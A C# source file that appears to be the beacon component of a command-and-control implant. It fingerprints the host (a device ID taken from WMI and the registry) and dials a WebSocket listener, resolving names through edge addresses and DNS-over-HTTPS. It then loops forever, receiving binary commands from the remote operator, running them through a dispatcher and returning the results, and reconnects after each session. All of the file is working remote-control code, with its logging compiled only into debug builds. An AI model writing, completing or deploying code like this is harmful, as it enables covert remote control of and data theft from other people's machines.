using System;

namespace CSharpAgent
{
    internal static class Beacon
    {
        /// <summary>One clock for a whole dial (<see cref="DialPlan.DialBudgetMs"/>): the edge
        /// addresses, the resolver, the final connect — ONE pass under it.</summary>
        private const int DialTimeoutMs = DialPlan.DialBudgetMs;
        private const int ReceiveSliceMs = 60000;   // idle Receive budget - a plain Timeout leaves the session up
        private const int SendTimeoutMs = 30000;

        /// <summary>What this process remembers about the listener between its dials: the edge
        /// address that carried a session goes first on the next dial.</summary>
        private static readonly DialMemory DialMemory = new DialMemory();

        internal static void Run(string beaconUrl)
        {
#if DEBUG
            Logger.Info("[3] Beacon.Run entered - WebSocket agent over the raw socket channel (ws:// plain, wss:// over the ported TLS 1.3 client)");
#endif
 
            if (!beaconUrl.StartsWith("ws://", StringComparison.OrdinalIgnoreCase) &&
                !beaconUrl.StartsWith("wss://", StringComparison.OrdinalIgnoreCase))
            {
#if DEBUG
                Logger.Error("[exit] H_URL is not a ws:// or wss:// URL - this breed speaks the WebSocket beacon only");
#endif
                return;
            }

            var headers = Identity.Build();
            var uuid = "";
            for (var i = 0; i < headers.Length; i++)
                if (headers[i][0] == "X-Device-Id") uuid = headers[i][1];
#if DEBUG
            Logger.Info("beaconing to " + beaconUrl + " as " + (uuid != "" ? uuid : "an unidentified machine"));

            // [4] - if [3] logged and this never does, Identity.Build threw (WMI/registry
            // access on the box) and the TypeInitializationException killed the process.
            // The OMITTED:… note names the header whose raw value carried wire-unsafe
            // bytes.
            Logger.Info("[4] identity - headers built, beaconing as {0}{1}",
                uuid != "" ? uuid : "AN UNIDENTIFIED MACHINE (empty X-Device-Id)",
                Identity.LastCleaningNote != "" ? " | " + Identity.LastCleaningNote : "");
#endif

            var connector = new AgentConnector();
            var resolver = new DohResolver(connector);

            var attempt = 0;
            while (true)
            {
                attempt++;

                var identity = Identity.Build();
                var upgrade = new HttpHeaders();
                for (var i = 0; i < identity.Length; i++)
                    upgrade.Add(identity[i][0], WireValue(identity[i][1]));

                // A NAME is dialled through the edge addresses first and resolved only when none
                // of them serves it; an address literal or a loopback name is dialled directly.
                // One pass under one clock: when it fails the dial is over, and so is this agent.
                WebSocketClient client;
                var code = WebSocketClient.Connect(beaconUrl, connector, resolver, upgrade, DialMemory, DialTimeoutMs, out client);
                if (code != NetError.Ok)
                {
#if DEBUG
                    Logger.Error("[exit] dial #{0} failed ({1}) - one pass under its {2} s clock, no retry loop", attempt, code.ToString(), DialTimeoutMs / 1000);

                    if (code == NetError.ResolveFailed)
                        Logger.Info("[exit] resolve - no edge address served the name and the DoH bootstrap (TLS to one.one.one.one / dns.google) failed; an address literal needs neither");
                    else if (code == NetError.Timeout)
                        Logger.Info("[exit] clock - the dial's clock ran out before any address completed the upgrade");
#endif
                    return;
                }
#if DEBUG
                Logger.Info("[5] ws session #{0} open - upgrade accepted, {1} identity headers shipped", attempt, identity.Length);
#endif

                var messages = 0;
                while (true)
                {
                    byte[] message;
                    var read = client.Receive(ReceiveSliceMs, out message);
                    if (read == NetError.Timeout) continue; // idle slice expired with no bytes - session stays up
                    if (read != NetError.Ok)
                    {
#if DEBUG
                        Logger.Error("[exit] ws session #{0} read failed ({1}) after {2} messages - session down", attempt, read.ToString(), messages);
#endif
                        break;
                    }
                    if (message.Length < 1)
                    {
#if DEBUG
                        Logger.Error("[exit] ws session #{0} got an empty message after {1} messages - session down", attempt, messages);
#endif
                        break;
                    }

                    messages++;
#if DEBUG
                    Logger.Info("[cmd] 0x{0:X2} - command message, {1} bytes, corrId {2}",
                        message[0], message.Length,
                        message.Length >= 5 ? BinaryReader.ReadU32(message, 1) : 0);

                    if (messages == 1)
                        Logger.Info("[6] ws session #{0} - first command received ({1} bytes)", attempt, message.Length);
#endif

                    var reply = Commands.Dispatch(message); // Exit never returns from Dispatch
                    if (reply == null) break; // unreachable - Exit kills the process; kept so a null can never wedge the loop
                    var sent = client.Send(reply, SendTimeoutMs);
                    if (sent != NetError.Ok)
                    {
#if DEBUG
                        Logger.Error("[exit] ws session #{0} reply failed ({1}) after {2} messages - session down", attempt, sent.ToString(), messages);
#endif
                        break;
                    }
#if DEBUG
                    if (messages == 1)
                        Logger.Info("[7] ws session #{0} - first reply sent ({1} bytes), session established", attempt, reply.Length);
#endif
                }

                ListingCursors.Default.CloseAll();
                client.Close(); // no-op when the channel already Failed - required on the empty-message path
#if DEBUG
                Logger.Info("ws session #{0} ended after {1} messages - reconnecting with a fresh identity block", attempt, messages);
#endif
            }
        }

        private static string WireValue(string value)
        {
            var cleaned = value.ToCharArray();
            for (var i = 0; i < cleaned.Length; i++)
            {
                var c = cleaned[i];
                cleaned[i] = c >= ' ' && c <= '~' ? c : '?';
            }
            return new string(cleaned);
        }
    }
}
